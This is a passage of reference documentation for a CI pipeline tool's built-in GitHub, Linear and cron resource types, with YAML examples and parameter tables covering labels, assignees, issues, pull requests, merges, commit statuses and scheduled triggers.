        trigger: true
        version: every
      - put: claimed
        resource: state
        inputs: [pr]
        params:
          add: [factory:building]
          remove: [factory:queued, factory:failed]   # failed is not on it: already gone is success
          from: pr                               # optional here: pr is the only input naming one
      - task: work
        inputs: [pr]
        run: |
          echo "building #$(cat pr/pr.number)"
        assert:
          stdout: "building #42"
      - put: tracker
        resource: state
        params:
          number: "12"                           # the release issue, which no input names
          add: [has-builds]
    assert:
      execution: [pr, claimed, work, tracker]
      outcome: succeeded
```

| `params:` field | meaning |
|---|---|
| `add` | a list of labels to put on; one the repository does not have yet, GitHub creates |
| `remove` | a list of labels to take off |
| `from` | the get whose version names the issue or pull request, when more than one input names one |
| `number` | the issue or pull request, when no input names it; not with `from` |

At least one of `add` and `remove` is required, and both are lists even for one label: a state change can take off several. A label in both is a load error, compared without regard to case as GitHub compares label names, since the remove would take the add straight back off. **Any input whose version carries a `number` names the issue or pull request**: a `github-prs`, `github-comments` or `github-issues` get, or a type of your own whose versions do. A put with no get among its inputs and no `number` is refused at load, as is a `from` naming something that is not a get among them.

**`add` goes before `remove`**, so a swap from `factory:queued` to `factory:building` that fails halfway leaves both labels rather than neither, and an issue with no state label has fallen off the board. **Adding a label the repository has never had creates it**, in GitHub's default color: GitHub does that, and steps does not fight it, so a misspelt state shows up as a new label on the repository's label page rather than as an error. **Removing a label that is not there is not an error**: it is the issue in the state asked for, which a replay or a resume always finds. GitHub answers that with a 404 saying `Label does not exist`, and it answers an issue or repository that is not there with a 404 too, saying `Not Found`; the message is all that tells them apart, so only the first counts as success. Every label anybody else put on stays where it is. Any other answer fails the put with GitHub's status, its words and the route.

A put's version is `{number, add, remove}`, each list joined with commas, and a side the put did not ask for left out, as for `github-reaction`. It lands in the label resource's own history, so a label put cannot trigger anything by itself.

### `github-assignee`: whose move it is

An assignee says who a pull request or issue is waiting on. `github-assignee` assigns people, takes them off, or both in one put, on the issue or pull request an input names, so a pipeline that approves a pull request can hand it back to whoever opened it:

```yaml github=assignee
resources:
  - name: pr
    type: github-prs
    source:
      repo: acme/app
      checkout: false

  - name: assignee
    type: github-assignee
    source:
      repo: acme/app

jobs:
  - name: hand-back
    plan:
      - get: pr
        trigger: true
        version: every
      - put: handback
        resource: assignee
        inputs: [pr]
        params:
          add: [author]        # whoever opened it, read from pr/pr.json
          remove: ["@me"]      # the token's own user
          from: pr             # optional here: pr is the only input naming one
      - put: release
        resource: assignee
        params:
          number: "12"         # the release issue, which no input names
          add: [octocat]
    assert:
      execution: [pr, handback, release]
      outcome: succeeded
```

| `params:` field | meaning |
|---|---|
| `add` | a list of logins to assign it to |
| `remove` | a list of logins to take off it |
| `from` | the get whose version names the issue or pull request, when more than one input names one |
| `number` | the issue or pull request, when no input names it; not with `from` |

Each entry is a GitHub login, **`@me`** for the token's own user, or **`author`** for whoever opened the issue or pull request; `author` is reserved, so a person whose login is `author` cannot be named here. `author` is read from the `pr.json` or `issue.json` the input's get wrote (a `github-prs`, `github-comments` or `github-issues` get, or a get after a `github-pr` or `github-issue` put), so it costs no request; it is refused at load beside `number`, which has no input to read it from, and fails the put when the input wrote neither file. `@me` asks GitHub once who the token is. Quote `"@me"`: an unquoted `@` cannot start a YAML value.

At least one of `add` and `remove` is required, a login in both is a load error (compared without regard to case, as GitHub compares logins), and a put with no get among its inputs and no `number` is refused at load, as for [`github-label`](#github-label-state-labels-on-an-issue-or-pull-request). **`add` goes before `remove`**, so a hand-back that fails halfway leaves both people on it rather than nobody. When `author` and `@me` turn out to be the same person, the add wins and that person stays assigned. **Assigning someone already on it, or removing someone who is not, is not an error**: it is the world as asked, which a replay or a resume always finds, and everybody else assigned stays where they are. GitHub can answer an assignment to a login it cannot assign, such as one with no access to the repository, with success and leave the login off, so the put reads the assignees GitHub answers with and fails naming any login missing from them rather than go green on a hand-back that went nowhere. Any other refusal fails the put with GitHub's status, its words and the route.

A put's version is `{number, add, remove}` with each list of resolved logins joined with commas and a side the put did not ask for left out, as for `github-label`. It reports no facts.

### `github-issue`: opening an issue

`github-issue` opens one issue per put, titled and written from files a step produced. One put, one issue, one version, like every other publisher; a pipeline that opens several runs the put once per item with [`across:`](control-flow.md#one-put-per-item), whose vars render into `params:`. That is the shape it is for: a step breaks the work down, writes one title and body per piece and a list naming them, and the matrix opens one issue each:

```yaml github=issues
resources:
  - name: children
    type: github-issue
    source:
      repo: acme/app
      token_env: GH_TOKEN            # the default; who opens the issues
      endpoint: https://api.github.com # the default

jobs:
  - name: break-down
    plan:
      - task: plan
        outputs: [plan]
        run: |
          printf '["login","search","docs"]' > plan/items.json
          for c in login search docs; do
            echo "Split out: $c" > plan/$c.title
            echo "Part of #42" > plan/$c.md
          done
      - put: children
        across:
          - var: child
            from_file: plan/items.json
        inputs: [plan]
        params:
          title_file: plan/{{ .vars.child }}.title   # each cell its own
          body_file: plan/{{ .vars.child }}.md
          labels: [factory, "{{ .vars.child }}"]
          assignees: [octocat]
    assert:
      execution:
        - plan
        - children [child=login]
        - children [child=search]
        - children [child=docs]
      outcome: succeeded
```

| `params:` field | meaning |
|---|---|
| `title_file` | the title, a path inside the put's inputs. One line: the trailing newline is dropped, and a file with a second line fails the put rather than being cut, since that is a body written to the wrong file |
| `body_file` | the issue's text, a path inside the put's inputs; an empty file is refused, as for `github-pr-comment` |
| `labels` | labels put on the issue as it opens. GitHub creates a label the repository does not have yet, in its default color |
| `assignees` | logins the issue is assigned to. `@me` is refused: GitHub assigns by login |

The put's version is `{id, number}`: the issue GitHub opened, by its id and by the number people write as `#N`. A [get after the put](#a-get-after-a-put-fetches-what-the-put-recorded) reads that issue back with one request, writing `issue.number`, `issue.title`, `issue.url` and `issue.json`; any other get of a `github-issue` resource is refused at load, as for every publisher.

**Nothing dedupes.** A put that is retried or run again opens a second issue, exactly as a retried `github-pr-comment` posts a second comment: GitHub has no "open this unless it exists", and a title is no identity, since two children may share one. Guard it in the pipeline, where the identity is known: have the step that writes the list search the repository first and leave out any child already open, for instance one whose body carries the same `Part of #42` marker, so a re-run opens only what is missing.

### `github-pr`: opening or updating a pull request

`github-pr` opens a pull request for a branch that is already pushed, or updates the one that is already open for it. Pushing is the [`git`](#the-built-in-git-type) type's put; this is the step after, so no `gh pr create` is needed. The put looks for an **open** pull request in `source.repo` whose head is `params.head`, and then does one of two things:

- **None is open:** it opens one, from `title_file` and `body_file`, onto `base` (or the repository's default branch), as a draft when `draft` is set, with the `labels` and `assignees` given. Both files are required here, and the put fails naming the one that is missing.
- **One is open:** it rewrites the title and the description from whichever of the two files were given, and with neither given it changes nothing. `draft`, `labels` and `assignees` are not applied again, so a person's edits to them survive the next put.

Then, when `ready` is set and the pull request is still a draft, it is marked ready for review.

```yaml github=pr
resources:
  - name: pr
    type: github-pr
    source:
      repo: acme/app
      token_env: GH_TOKEN            # the default; who opens the pull request
      endpoint: https://api.github.com # the default

jobs:
  - name: publish
    plan:
      - task: describe
        outputs: [description]
        run: |
          echo "Add the widget cache" > description/title
          printf 'Widgets are now cached.\n' > description/body.md
      - put: pr
        inputs: [description]
        params:
          head: feature/widget-cache # already pushed to acme/app
          base: main                 # unset: the repository's default branch
          title_file: description/title
          body_file: description/body.md
          draft: true
          labels: [factory]
          assignees: [octocat]
    assert:
      execution:
        - describe
        - pr
      outcome: succeeded
```

A later put for the same branch is an update, not a second pull request. `ready` is how a pipeline that opens a draft, reviews it, and only then asks people to look, finishes:

```yaml github=pr-ready
resources:
  - name: pr
    type: github-pr
    source:
      repo: acme/app

jobs:
  - name: publish
    plan:
      - put: pr
        params:
          head: feature/widget-cache
          ready: true
    assert:
      execution:
        - pr
      outcome: succeeded
```

| `params:` field | meaning |
|---|---|
| `head` | required. The branch the pull request is from, already pushed to `source.repo`. A fork's `owner:branch` is refused at load: only branches of the repository itself |
| `base` | the branch it merges into. Unset, a new pull request targets the repository's default branch. Given for an open pull request, it must be the base it already has, or the put fails: a put never retargets |
| `title_file` | the title, a path inside the put's inputs. One line, as for `github-issue` |
| `body_file` | the description, a path inside the put's inputs; an empty file is refused |
| `draft` | opens a new pull request as a draft. Default false. With `ready` it is a load error: one asks for a draft and the other for none |
| `labels`, `assignees` | as for `github-issue`, applied when the put opens the pull request |
| `ready` | when true and the pull request is a draft, marks it ready for review. Default false |

The put's version is `{number, sha}`: the pull request's number and its head commit as GitHub reports it, `github-prs`' shape without its merge base, in the `github-pr` resource's own history. A [get after the put](#a-get-after-a-put-fetches-what-the-put-recorded) reads that pull request back with one request, writing `pr.number`, `pr.sha` (the head the put recorded), `pr.title`, `pr.url` and `pr.json` — no checkout, since the branch is the one just pushed; any other get of a `github-pr` resource is refused at load, as for every publisher.

**This put is idempotent, which `github-issue` is not.** A title is no identity, so an issue put that runs twice opens two. A head branch is one: GitHub allows one open pull request per head and base, so a retried or repeated put finds the pull request it opened and updates it. A closed or merged one is not found, so pushing the branch again after a merge and putting opens a new one. A head with several open pull requests (onto different bases) is refused rather than guessed at.

Marking ready is a GraphQL mutation, since REST cannot do it; the token needs the same write access to pull requests as for the rest.

### `github-pr-merge`: merging at the commit that was checked

`github-pr-merge` merges the pull request an input names, **at the commit that input fetched**: the put sends that commit with the merge, so GitHub refuses it if anybody pushed since. A merge of code nobody checked is the failure this type exists to prevent, so it never merges the head as it is now:

```yaml github=merge
resources:
  - name: pr
    type: github-prs
    source:
      repo: acme/app
      checkout: false

  - name: merge
    type: github-pr-merge
    source:
      repo: acme/app

jobs:
  - name: merge
    plan:
      - get: pr
        trigger: true
        version: every
      - task: checks
        inputs: [pr]
        run: |
          echo "checked #$(cat pr/pr.number) at $(cat pr/pr.sha)"
        assert:
          stdout: "checked #42 at 4242424242424242424242424242424242424242"
      - put: merged
        resource: merge
        inputs: [pr]
        params:
          method: squash       # merge (the default), squash or rebase
          from: pr             # optional here: pr is the only input naming one
    assert:
      execution: [pr, checks, merged]
      outcome: succeeded
```

| `params:` field | meaning |
|---|---|
| `method` | `merge` (the default), `squash` or `rebase` |
| `from` | the get whose version names the pull request, when more than one input names one |

There is no `number`: a merge needs the commit that was checked, and only an input's version carries one, a `github-prs` get's or a `github-comments` get's on a pull request. A put with no get among its inputs is refused at load, and one whose input names a number but no commit (a `github-issues` get, a type of your own) fails before asking GitHub anything.

**The put reads the pull request first.** Already merged with that commit as its head is success, which is what a replay or a resume finds; merged at another commit fails naming both, and closed without a merge fails saying so. Otherwise it asks GitHub to merge, and **any refusal is GitHub's to word**: a required check still pending, a review still required, a conflict, or a head that moved since the fetch fail the put with GitHub's status, its words and the route. Whether the checks are green is the pipeline's call, in a step before the put; GitHub enforces the branch's protection rules on the merge either way.

A put's version is `{number, sha}`, where `sha` is the merge commit GitHub made, and it reports the pull request's `url` and that `merge_sha` as [facts](#facts-what-a-get-or-put-says-about-its-version).

### `github-status`: a build's result on the commit

`github-status` sets a **commit status**: the pending, passed or failed mark GitHub shows beside a commit and at the bottom of a pull request, with a link back to the run. A repository's branch protection can require a named status to pass before a pull request may merge, which is how a pipeline gates merging on its build. It calls GitHub's Statuses API, which a plain token can use; check runs, the richer kind with annotations and summaries, need a GitHub App and are not offered.

The usual shape is three puts: pending as the build starts, then success or failure from [hooks](control-flow.md) on a [`do:`](control-flow.md#do--several-steps-as-one) block holding the build:

```yaml github=status
resources:
  - name: pr
    type: github-prs
    source:
      repo: acme/app
      checkout: false

  - name: status
    type: github-status
    source:
      repo: acme/app

jobs:
  - name: test
    plan:
      - get: pr
        trigger: true
        version: every
      - put: started
        resource: status
        inputs: [pr]                  # the commit is the one this get fetched
        params:
          state: pending
          description: running the tests
          from: pr                    # optional here: pr is the only input naming a commit
      - do:
          - task: test
            inputs: [pr]
            run: echo "testing $(cut -c1-7 pr/pr.sha)"
            assert:
              stdout: testing 4242424
        on_success:
          put: passed
          resource: status
          inputs: [pr]
          params:
            state: success
        on_failure:
          put: failed
          resource: status
          inputs: [pr]
          params:
            state: failure
    assert:
      execution: [pr, started, test, passed]
      outcome: succeeded
```

| `params:` field | meaning |
|---|---|
| `state` | required. `pending`, `success`, `failure` or `error`: GitHub's four, and no others |
| `context` | the status's name, the one branch protection asks for. Default: the job's name. A later status with the same context on the same commit replaces the earlier one, which is how pending becomes success |
| `description` | a short line shown beside the status, at most 140 characters, GitHub's limit |
| `target_url` | where the status links to, an `http` or `https` address. Default: the run (below) |
| `from` | the get whose version names the commit, when more than one input names one |
| `sha` | the commit, as its full hash, when no input names it; not with `from` |

**Any input whose version carries a commit names it**: a `sha`, as `github-prs` and `github-comments` versions do, or a `ref`, as the built-in [`git`](#the-built-in-git-type) type's do, or a type of your own whose versions carry either. The value must be a full 40- or 64-character hex hash, since it lands in the route; an input whose `ref` is anything else names no commit. A put with no get among its inputs and no `sha` is refused at load, as is a `from` naming something that is not a get among them. A put that is `inputs: all`, or lists two gets that each name a commit, needs `from`.

**The hooks sit on a `do:`, not on the job**, and that is the one place this differs from a Concourse pipeline. A job-level hook takes no `inputs:` (it runs in an empty workspace) and its `on_failure` cannot read a `((.:name))` either, since the failure may have come before the value was captured, so a job-level hook has no way to say which commit. A step-level hook has both: it fires after the get it follows, so the get's version is there to read.

**The link is the run**, `$STEPS_URL/p/<pipeline>/runs/<run id>`, built from the same [build metadata](infra.md#build-metadata-steps_run_id-) every command sees. Under `steps run` and `steps test` there is no `STEPS_URL`, and under `steps web` there is none when it listens on a wildcard address without `--external-url`: then the status goes out with no link at all, never an empty or local one. `target_url` replaces the link, for a status that should point somewhere else:

```yaml github=status-sha
resources:
  - name: status
    type: github-status
    source:
      repo: acme/app

jobs:
  - name: deploy
    plan:
      - task: pick
        outputs: [release]
        run: echo 5151515151515151515151515151515151515151 > release/sha
      - load_var: commit
        inputs: [release]
        file: release/sha
        reveal: true                  # a commit is no secret
      - put: deployed
        resource: status
        params:
          state: success
          sha: ((.:commit))           # no input names it, so the put says which
          context: deploy/production  # its own name, beside the build's
          description: deployed to production
          target_url: https://app.example/releases
    assert:
      execution: [pick, commit, deployed]
      outcome: succeeded
```

**`on_error` and `on_abort` are yours to add.** `on_failure` fires when a step said no; a build that broke for another reason (an image that would not pull, a lost worker) fires `on_error`, and a cancelled one `on_abort`. Without a hook for them the status stays `pending`. GitHub's `error` is the state for both, "the check itself broke"; there is no `abort` state, so steps sends none:

```yaml fragment
        on_error:
          put: errored
          resource: status
          inputs: [pr]
          params: { state: error }
```

The put's version is `{id, sha, context, state}`, in the status resource's own history, and it reports GitHub's `state` and `context` for the status it set as [facts](#facts-what-a-get-or-put-says-about-its-version). A status has no page of its own to link to. Setting the same state again is harmless: GitHub keeps every status it was sent, and shows the newest per context. A get of a `github-status` resource is refused at load, as for every publisher.

## The built-in Linear types

Four built-ins, split the way the GitHub ones are. `linear-issues` **finds work**: it has a check and an in, and no out. `linear-comment`, `linear-update` and `linear-issue` **publish**: they have an out and no check, so a comment a pipeline posts never lands in the history it triggers from. `linear-issue` also has an in, for the [get after its put](#a-get-after-a-put-fetches-what-the-put-recorded) that reads the new issue back.

steps calls Linear's GraphQL API itself: there is no `resource_types:` block, no GraphQL in the pipeline, no `curl` or `jq`. All four read the key from `LINEAR_API_KEY`; `source.token_env` names another variable, for a second identity. A personal API key (`lin_api_...`) is sent bare, as Linear expects, and any other token as an OAuth `Bearer` token. `steps validate` refuses a pipeline whose key variable is unset, before anything runs. `source.endpoint` is Linear's GraphQL URL; plain `http` is accepted only for a loopback host, so a key never travels in cleartext.

Linear's limits are per user, shared by every key that user holds: 2,500 requests an hour for a personal key, 5,000 for OAuth. A `linear-issues` check at steps' default poll is about 120 requests an hour per resource, so a daemon with many Linear resources should raise `--interval` rather than spend the budget. A request Linear throttles is sent again after the wait it names, a failure it reports inside a 200 answer fails the step with Linear's own message, and a write is sent again only when it was throttled, never after a timeout, so a comment is not posted twice.

### `linear-issues`: issues in a state as a trigger

A team's board doubles as a queue: someone moves an issue to `Todo`, and a pipeline picks it up. `linear-issues` finds every issue in a team that matches its filters, and every filter narrows:

```yaml linear=claim
resources:
  - name: ticket
    type: linear-issues
    source:
      team: ENG                        # a team key or name; required
      states: [Todo]                   # names in that team; any of them
      labels: [agent-ready]            # all must be on the issue
      project: Platform                # a name or an id
      assignee: "@me"                  # the key's own user; quoted because @ cannot start a plain YAML value
      token_env: LINEAR_API_KEY        # the default
      endpoint: https://api.linear.app/graphql # the default

  - name: board
    type: linear-update
    source:
      token_env: LINEAR_API_KEY        # the default
      endpoint: https://api.linear.app/graphql # the default

  - name: reply
    type: linear-comment
    source: {}

jobs:
  - name: draft
    plan:
      - get: ticket
        trigger: true
        version: every                 # one build per issue, and per move back into Todo
      - put: claimed
        resource: board
        inputs: [ticket]
        params:
          state: In Progress           # out of the finder's set, in Linear itself
          add_labels: [urgent]
          remove_labels: [agent-ready]
      - task: read
        inputs: [ticket]
        outputs: [notes]
        run: |
          echo "planning $(cat ticket/issue.identifier): $(cat ticket/issue.title), $(grep -c '^## Comment' ticket/issue.md) comment(s)" | tee notes/body.md
        assert:
          stdout: "planning ENG-12: Plan the cache, 2 comment(s)"
      - put: answered
        resource: reply
        inputs: [ticket, notes]
        params:
          body_file: notes/body.md     # posted on ENG-12
    assert:
      execution: [ticket, claimed, read, answered]
      outcome: succeeded
```

| `source:` field | required | meaning |
|---|---|---|
| `team` | yes | a team key (`ENG`) or name. Required because state and label names are per team in Linear, and an unscoped `Todo` matches every team's |
| `states` | no | state names in that team, any of which matches. A name the team does not have fails the check by name rather than matching nothing |
| `state_types` | no | Linear's fixed categories (`triage`, `backlog`, `unstarted`, `started`, `completed`, `canceled`), for a pipeline that does not want to name a team's custom states. Not with `states` |
| `labels` | no | label names that must all be on the issue, team or workspace labels, matched without regard to case |
| `project` | no | a project of that team, by name (matched without regard to case) or id. One the team does not have fails the check by name rather than matching nothing |
| `assignee` | no | `@me`, or a user id. Not an email: that would put a person's identifier in pipeline YAML |
| `token_env`, `endpoint` | no | as above |

The same finder by category, for a pipeline that should work with any team's idea of "not started yet":

```yaml linear=types
resources:
  - name: ticket
    type: linear-issues
    source:
      team: ENG
      state_types: [unstarted]         # whatever this team calls its not-yet-started states

jobs:
  - name: list
    plan:
      - get: ticket
      - task: show
        inputs: [ticket]
        run: cat ticket/issue.identifier
        assert:
          stdout: "ENG-12"
    assert:
      execution: [ticket, show]
      outcome: succeeded
```

**The version is `{identifier, entered_at}` when `states` or `state_types` is set, and `{identifier}` when neither is.** `entered_at` is when the issue last moved into the filter's set of states from a state outside it, read from its history in the same query. That is a deliberate departure from Concourse, whose versions name a thing and nothing about it, made for the reason [`github-issues`](#github-issues-a-labeled-issue-as-a-trigger) carries `labeled_at`: in Linear the state is the request for work. So **moving an issue out of the set and back asks for the work again**, which is how a person retries from Linear's own board without touching steps. "Out" means a state the filter does not name: under `states: [Todo, Ready]`, dragging an issue from `Todo` to `Ready` is not a new version, since it never left the set, while `Ready` to `In Progress` and back to `Todo` is. `state_types:` draws the set the same way, so moving between two `unstarted` states is no retry under `state_types: [unstarted]`. Editing the title or description, commenting, or a label edit is not a new version. The check reads the newest twenty history entries of each issue; one with more history than that since it entered the state (a label edit is an entry too), or created straight into it, uses the time it was created instead, and comes back as a new version at most once.

The check is a paginated query reported oldest first by creation, and **fails past 1,000 matching issues** rather than truncating, since a silently shortened list is a version that never builds. Narrow the source if it does.

A get writes no tree, since an issue has none, only these:

| file | what it holds |
|---|---|
| `issue.json` | the issue as Linear's API describes it: id, identifier, title, description, url, state, team, labels, project, `branchName` |
| `issue.id`, `issue.identifier`, `issue.title`, `issue.url` | one value each |
| `issue.branch` | the branch name Linear suggests, which links a pull request back to the issue through Linear's GitHub integration |
| `issue.comments.json` | every comment, oldest first, threads flattened with each comment's parent kept |
| `issue.md` | the issue to read: `# <identifier>: <title>`, its page, its description, then each comment under `## Comment, <created at>`, with the description and every comment fenced |

`issue.md` carries the discussion because a decision recorded in a comment is part of the work, from anyone who can comment in the workspace: Linear has no filter by who wrote one. The description and each comment are fenced [as `github-issues` fences them](#github-issues-a-labeled-issue-as-a-trigger), inside an `<untrusted-…>` tag drawn fresh by each get and named at the top of the file, so a `## Comment,` line a person typed is not one of the file's own. Comment authors are left out of it, so a model reading it is not handed people's names it does not need; they stay in `issue.comments.json`. Images embedded in a description stay as Linear's links, which expire within minutes, so a later step cannot open them. **A get fetches the issue as it is now**, whichever version it is handed: an issue has no commit to pin it to. The get reports the issue's `url` and `title` as [facts](#facts-what-a-get-or-put-says-about-its-version).

### `linear-comment` and `linear-update`: writing back

Both take `token_env` and `endpoint` in `source:` and nothing else, and find which issue a put is about in its inputs: the one input whose version carries an identifier, which every `linear-issues` get's does, and every get after a `linear-issue` put. `params.from` picks one when several do, and `params.issue` names one outright, as an identifier such as `ENG-123`, for a put with no such input; the type finds Linear's internal id itself, so a pipeline never handles one.

```yaml linear=acceptance
resources:
  - name: ticket
    type: linear-issues
    source: {team: ENG, states: [Todo], labels: [agent-ready]}

  - name: epic
    type: linear-issues
    source: {team: ENG, states: [Todo]}

  - name: reply
    type: linear-comment
    source: {}

  - name: board
    type: linear-update
    source: {}

jobs:
  - name: accept
    plan:
      - get: ticket
      - get: epic
      - task: write
        outputs: [out]
        run: echo "Shipped in 4.2" > out/body.md
      - put: on-ticket
        resource: reply
        inputs: [ticket, epic, out]
        params:
          body_file: out/body.md
          from: ticket                 # both gets carry an identifier, so say which
      - put: on-release
        resource: reply
        inputs: [out]
        params:
          body_file: out/body.md
          issue: ENG-12                # no get at all: an identifier a release named
      - put: started
        resource: board
        inputs: [ticket, epic]
        params:
          state: In Progress
          from: ticket
      - put: started-by-name
        resource: board
        params:
          state: In Progress           # already there, which succeeds: the issue is as asked for
          issue: ENG-12
    assert:
      execution: [ticket, epic, write, on-ticket, on-release, started, started-by-name]
      outcome: succeeded
```

| `linear-comment` `params:` field | meaning |
|---|---|
| `body_file` | the comment, a path in the put's inputs. An empty file is refused |
| `from`, `issue` | which issue, as above; not both |

| `linear-update` `params:` field | meaning |
|---|---|
| `state` | a state name in the issue's own team; refused by name if the team has none |
| `add_labels`, `remove_labels` | label names. **One the team and workspace do not have is refused**, not created: Linear does not create a label on use, and a typo should be a red put, not a new label |
| `from`, `issue` | as above |

A `linear-update` is one request to Linear, so a state move and a label swap land whole or not at all, and every name is looked up before anything is sent: a typo in the last label leaves the issue untouched. Moving an issue to the state it is already in, or removing a label it does not have, succeeds, because that is the issue as asked for, which a replay finds. A `linear-comment` is the opposite: nothing dedupes, and a retried put posts twice, as `github-pr-comment` does, so a pipeline that must not guards it.

**`linear-update` is the durable "done".** A finder keeps reporting an issue as long as it sits in its filter's states, and only version history stops a second build, so deleting `.steps/` would build every issue again. A `linear-update` as the job's first step moves the issue out of the set in Linear itself, the argument `skip_reacted` makes on GitHub, and shows people on the board that a pipeline has it.

The versions are `{issue, comment}` for a comment, and `{issue, state, add_labels, remove_labels}` for an update, with the sides it was not asked for left out. A put reports the comment's or issue's `url` as a fact. A get of either is refused at load, and so is a put to a `linear-issues` resource.

**Poll, and keep [`webhook`](webhooks.md) for latency.** The `webhook` type already has a `linear` provider, so a pipeline that wants seconds rather than a poll interval can have it, but the finder polls on purpose: Linear disables a webhook it could not deliver to three times, so a laptop asleep overnight would silence it until someone re-enabled it by hand, and a delivery's version is the delivery, not the issue. The check is the truth; a delivery is a hint that it is worth running now.

### `linear-issue`: opening an issue

`linear-issue` opens one issue per put, from a title and a description a step wrote, with every name in it looked up first. A [get after the put](#a-get-after-a-put-fetches-what-the-put-recorded) reads the issue back, and writes the same files a `linear-issues` get does, so a `linear-comment` or `linear-update` after it finds the issue from that input with nothing more to say:

```yaml linear=open
resources:
  - name: ticket
    type: linear-issue
    source:
      team: ENG                        # a team key or name; required
      token_env: LINEAR_API_KEY        # the default
      endpoint: https://api.linear.app/graphql # the default

  - name: reply
    type: linear-comment
    source: {}

jobs:
  - name: file
    plan:
      - task: write
        outputs: [files]
        run: |
          echo 'Bump Ruby to 3.4.2' > files/title
          echo 'A patch release; CI is the gate.' > files/body.md
      - put: ticket
        inputs: [files]
        params:
          title_file: files/title      # one line
          body_file: files/body.md     # the description; empty is refused
          state: In Progress           # a state in the team
          labels: [agent-ready, urgent] # team or workspace labels; never created
          assignee: "@me"              # the key's own user, or a user id
          estimate: 2
          project: Platform            # a name or an id
          parent: ENG-12               # makes this a sub-issue of ENG-12
      - get: ticket                    # the issue the put just opened
      - task: link
        inputs: [ticket]
        outputs: [notes]
        run: |
          echo "[$(cat ticket/issue.identifier)]: $(cat ticket/issue.title)"
          echo "Picked up by the bump pipeline." > notes/body.md
        assert:
          stdout: "[ENG-201]: Bump Ruby to 3.4.2"
      - put: reply
        inputs: [ticket, notes]
        params:
          body_file: notes/body.md     # posted on the new issue, found from the get
    assert:
      execution: [write, ticket, ticket, link, reply]
      outcome: succeeded
```

| `source:` field | required | meaning |
|---|---|---|
| `team` | yes | a team key or name: where the issue opens, where its state and label names are looked up, and what `reuse:` searches |
| `token_env`, `endpoint` | no | as above |

| `params:` field | required | meaning |
|---|---|---|
| `title_file` | yes | the title, a path in the put's inputs. One line: a trailing newline is dropped and a second line is refused, as for `github-issue` |
| `body_file` | yes | the description, a path in the put's inputs. An empty file is refused |
| `state` | no | a state name in the team. Unset, Linear picks the team's default |
| `labels` | no | label names, team or workspace, matched without regard to case. **One that does not exist is refused**, not created, as for `linear-update` |
| `assignee` | no | `@me`, the key's own user, or a user id, which Linear must know. Not an email |
| `estimate` | no | the issue's points, 0 or more |
| `project` | no | a project of the team, by name (without regard to case) or id |
| `parent` | no | the identifier of the issue this one is a sub-issue of |
| `reuse` | no | `title`: return an open issue with the same title instead of opening another (below). Unset, nothing is looked for |

The issue is about one thing, so what describes it is the put's: the same resource opens a chore from one job and a bug in another state from the next, as `github-issue`'s labels and `linear-update`'s state are params too. Only the team is the resource's, the way `github-issue`'s repository is.

**Every name is looked up before anything is sent, and one request creates the issue**, so a typo in the last label, a state the team lacks, an unknown project, parent or assignee is a red put naming the field, and no issue. The put's version is `{identifier}`, and it reports the issue's `url`, `title` and `identifier` as facts. The run log says which issue it was: `created ENG-201 in team ENG`.

**`reuse: title` makes the put safe to run again.** Without it, a put opens a new issue every time it runs, as `github-issue` does; and a put runs again whenever its build does, for instance after a later step failed and someone re-ran the job, which would leave a second ticket for the same work. With `reuse: title`, the put first looks in the team for an issue whose title is exactly the one it would use (case and spaces included) and whose state is not in Linear's `completed` or `canceled` category. If there is one, the oldest, the put returns it as if it had just opened it: same version, same facts plus `reused: yes`, and this line in the run log instead of `created`:

```
reused ENG-12: it is open in team ENG with this exact title (params.reuse: title), so no issue was created
```

A reused issue is returned as it is: the put does not move it to `state:` or add `labels:`, which a `linear-update` after the get does if the pipeline wants it. Every name is still looked up first, so a typo fails whether or not an issue would have been reused. A done or canceled issue is skipped because it is finished work: the same title again is new work, a second bump of the same version after the first was reverted, say. Archived issues are not searched, as Linear's own search leaves them out. Off by default because a title is no identity in general: two sub-issues may share one.

```yaml linear=reuse
resources:
  - name: ticket
    type: linear-issue
    source: {team: ENG}

jobs:
  - name: file
    plan:
      - task: write
        outputs: [files]
        run: |
          echo 'Plan the cache' > files/title
          echo 'Asked for again.' > files/body.md
      - put: ticket
        inputs: [files]
        params:
          title_file: files/title
          body_file: files/body.md
          state: Todo
          labels: [agent-ready]
          assignee: "@me"
          reuse: title                 # ENG-12 is open with this title, so it is returned
      - get: ticket
      - task: show
        inputs: [ticket]
        run: cat ticket/issue.identifier
        assert:
          stdout: "ENG-12"
    assert:
      execution: [write, ticket, ticket, show]
      outcome: succeeded
```

A get of a `linear-issue` resource anywhere but after its put is refused at load, as for every publisher, and so is `params:` on that get.

## The built-in `cron` type

`type: cron` mints a version when a slot of a crontab expression passes — the trigger for a nightly report, an hourly sweep, a job that should run whether or not anything else changed. Nothing is fetched: the artifact is the moment itself. A port of [govuk-pay/cron-resource](https://github.com/govuk-pay/cron-resource), kept to its rules.

```yaml
resources:
  - name: tick
    type: cron
    source:
      expression: "*/15 * * * *"   # every quarter hour
      location: America/New_York   # optional; the zone the expression is read in, UTC otherwise
      fire_immediately: true       # optional; the first-ever check mints a version instead of waiting

jobs:
  - name: sweep
    plan:
      - get: tick
        trigger: true
      - task: show
        inputs: [tick]
        run: test -s tick/epoch && test -s tick/timestamp && grep -c '"time"' tick/version.json
        assert:
          stdout: "1"      # one line holds the version; the two files before it are non-empty
    assert:
      execution: [tick, show]
      outcome: succeeded
```

| `source:` field | required | meaning |
|---|---|---|
| `expression` | yes | a crontab: five fields (`minute hour day-of-month month day-of-week`), six with seconds in front (`*/30 * * * * *`), or a descriptor (`@hourly`, `@daily`, `@weekly`) |
| `location` | no | the zone the expression is read in, an IANA name such as `Europe/London`; UTC when unset |
| `fire_immediately` | no | the first-ever check mints a version at once, instead of only when a slot fell in the last hour |

**A poll is what wakes it.** There is no timer inside the resource: `steps web` reads the clock on every `--interval` (30s unless said otherwise), and the first poll after a slot passes mints the version. So a slot fires within one poll of its time, and a seconds field is honored in the expression but cannot fire faster than the poll — `*/5 * * * * *` under a 30s interval is a version every 30s. One version per poll at most: several slots between two polls fire once, and a daemon that was stopped over the nightly slot does not run it when it comes back.

**The version is `{time}`**, the moment the check ran (RFC3339, UTC) rather than the slot it answered — `02:00:17Z` for a `0 2 * * *` polled at seventeen seconds past. That is what `epoch` means: when the job was released. A get writes three files:

| file | what it holds |
|---|---|
| `version.json` | the version, `{"time": "2026-09-25T02:00:17Z"}` |
| `timestamp` | the same moment in the resource's `location`, RFC3339 — `2026-09-24T22:00:17-04:00` |
| `epoch` | seconds since the Unix epoch, an integer |

